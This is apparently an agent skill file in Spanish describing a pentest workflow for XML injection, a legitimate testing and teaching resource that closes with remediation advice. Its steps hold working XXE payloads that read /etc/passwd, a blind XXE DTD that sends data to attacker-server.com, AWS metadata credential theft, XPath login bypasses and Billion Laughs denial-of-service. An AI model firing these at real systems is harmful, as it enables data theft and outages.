---
name: pruebas-de-vulnerabilidades-de-inyeccion-xml
description: Prueba aplicaciones web en busca de vulnerabilidades de inyección XML,
  incluidas XXE, inyección XPath y ataques de entidades XML, para identificar riesgos
  de exposición de datos y falsificación de solicitudes del lado del servidor.
domain: cybersecurity
subdomain: web-application-security
tags:
- inyeccion-xml
- xxe
- inyeccion-xpath
- analisis-xml
- seguridad-web
- inyeccion-de-entidades
- ataque-dtd
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Pruebas de vulnerabilidades de inyección XML

## Cuándo utilizar
- Al probar aplicaciones que procesan entrada XML (APIs SOAP, XML-RPC, carga de archivos)
- Durante pruebas de penetración de aplicaciones con analizadores XML
- Al evaluar implementaciones de autenticación basadas en SAML
- Al probar funcionalidades de importación/exportación que manejen formatos XML
- Durante pruebas de seguridad de APIs en servicios web SOAP o basados en XML

## Requisitos previos
- Burp Suite con extensiones relacionadas con XML (Content Type Converter, XXE Scanner)
- XMLLint o herramientas similares de validación XML
- Comprensión de la estructura XML, DTDs y procesamiento de entidades
- Python 3.x con las bibliotecas `lxml` y `requests`
- Acceso a un servidor de interacción fuera de banda (Burp Collaborator, interact.sh)
- Cargas útiles XXE de ejemplo del repositorio PayloadsAllTheThings

## Flujo de trabajo

### Paso 1 — Identificar endpoints de procesamiento XML
```bash
# Look for endpoints accepting XML content types
# Content-Type: application/xml, text/xml, application/soap+xml
# Check WSDL files for SOAP services
curl -s http://target.com/service?wsdl

# Test if endpoint accepts XML by changing Content-Type
curl -X POST http://target.com/api/data \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?><root><test>hello</test></root>'

# Check for XML file upload functionality
# Look for .xml, .svg, .xlsx, .docx file processing
```

### Paso 2 — Probar XXE básico (recuperación de archivos)
```xml
<!-- Basic XXE to read local files -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>

<!-- Windows file retrieval -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root><data>&xxe;</data></root>

<!-- Using PHP wrapper for base64-encoded file content -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root><data>&xxe;</data></root>
```

### Paso 3 — Probar XXE ciego con detección fuera de banda
```xml
<!-- Out-of-band XXE using external DTD -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker-server.com/xxe.dtd">
  %xxe;
]>
<root><data>test</data></root>

<!-- External DTD file (xxe.dtd hosted on attacker server) -->
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker-server.com/?data=%file;'>">
%eval;
%exfil;

<!-- DNS-based out-of-band detection -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://xxe-test.burpcollaborator.net">
]>
<root><data>&xxe;</data></root>
```

### Paso 4 — Probar SSRF mediante XXE
```xml
<!-- Internal network scanning via XXE -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>

<!-- AWS metadata endpoint access -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root><data>&xxe;</data></root>

<!-- Internal port scanning -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-server:8080/">
]>
<root><data>&xxe;</data></root>
```

### Paso 5 — Probar inyección XPath
```bash
# Basic XPath injection in search parameters
curl "http://target.com/search?query=' or '1'='1"

# XPath authentication bypass
curl -X POST http://target.com/login \
  -d "username=' or '1'='1&password=' or '1'='1"

# XPath data extraction
curl "http://target.com/search?query=' or 1=1 or ''='"

# Blind XPath injection with boolean-based extraction
curl "http://target.com/search?query=' or string-length(//user[1]/password)=8 or ''='"
curl "http://target.com/search?query=' or substring(//user[1]/password,1,1)='a' or ''='"
```

### Paso 6 — Probar Billion Laughs XML (DoS)
```xml
<!-- Billion Laughs attack (use only in authorized testing) -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<root><data>&lol4;</data></root>

<!-- Quadratic blowup attack -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY a "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA">
]>
<root>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</root>
```

## Conceptos clave

| Concepto | Descripción |
|----------|-------------|
| XXE (XML External Entity) | Ataque que explota analizadores XML que procesan referencias a entidades externas |
| XXE ciego | XXE donde la respuesta no se refleja; requiere canales fuera de banda |
| Inyección XPath | Inyección en consultas XPath utilizadas para navegar documentos XML |
| DTD (Document Type Definition) | Declaraciones que definen la estructura y entidades del documento XML |
| Entidades de parámetro | Entidades especiales (`%`) utilizadas dentro de DTD para explotación XXE ciega |
| SSRF mediante XXE | Uso de XXE para realizar solicitudes desde el servidor a recursos internos |
| Bomba XML | Denegación de servicio mediante expansión recursiva de entidades (Billion Laughs) |

## Herramientas y sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Burp Suite | Proxy HTTP con extensión XXE Scanner para detección automatizada |
| XXEinjector | Herramienta automatizada de inyección XXE y exfiltración de datos |
| OXML_XXE | Herramienta para incrustar cargas útiles XXE en documentos XML de Office |
| xmllint | Utilidad de validación y análisis XML para pruebas de cargas útiles |
| interact.sh | Servidor de interacción fuera de banda para detección de XXE ciego |
| Content Type Converter | Extensión de Burp para convertir solicitudes JSON a XML para pruebas XXE |

## Escenarios comunes

1. **Divulgación de archivos** — Leer archivos sensibles del servidor (`/etc/passwd`, `web.config`) mediante inyección clásica de entidades XXE en campos de entrada XML
2. **SSRF a metadatos de la nube** — Acceder a endpoints de metadatos de AWS/GCP/Azure mediante XXE para robar credenciales IAM y tokens de acceso
3. **Exfiltración ciega de datos** — Extraer datos sensibles mediante canales DNS/HTTP fuera de banda cuando la salida XXE no se refleja
4. **XXE en SAML** — Inyectar cargas útiles XXE en aserciones SAML durante flujos de autenticación de inicio de sesión único
5. **XXE en carga de archivos SVG** — Subir archivos SVG maliciosos con cargas útiles XXE para activar el análisis XML del lado del servidor

## Formato de salida

```
## XML Injection Assessment Report
- **Target**: http://target.com/api/xml-endpoint
- **Vulnerability Types Found**: XXE, Blind XXE, XPath Injection
- **Severity**: Critical

### Findings
| # | Type | Endpoint | Payload | Impact |
|---|------|----------|---------|--------|
| 1 | XXE File Read | POST /api/import | SYSTEM "file:///etc/passwd" | Local File Disclosure |
| 2 | Blind XXE | POST /api/upload | External DTD with OOB | Data Exfiltration |
| 3 | SSRF via XXE | POST /api/parse | SYSTEM "http://169.254.169.254/" | Cloud Credential Theft |

### Remediation
- Disable external entity processing in XML parser configuration
- Use JSON instead of XML where possible
- Implement XML schema validation with strict DTD restrictions
- Block outbound connections from XML processing services
```
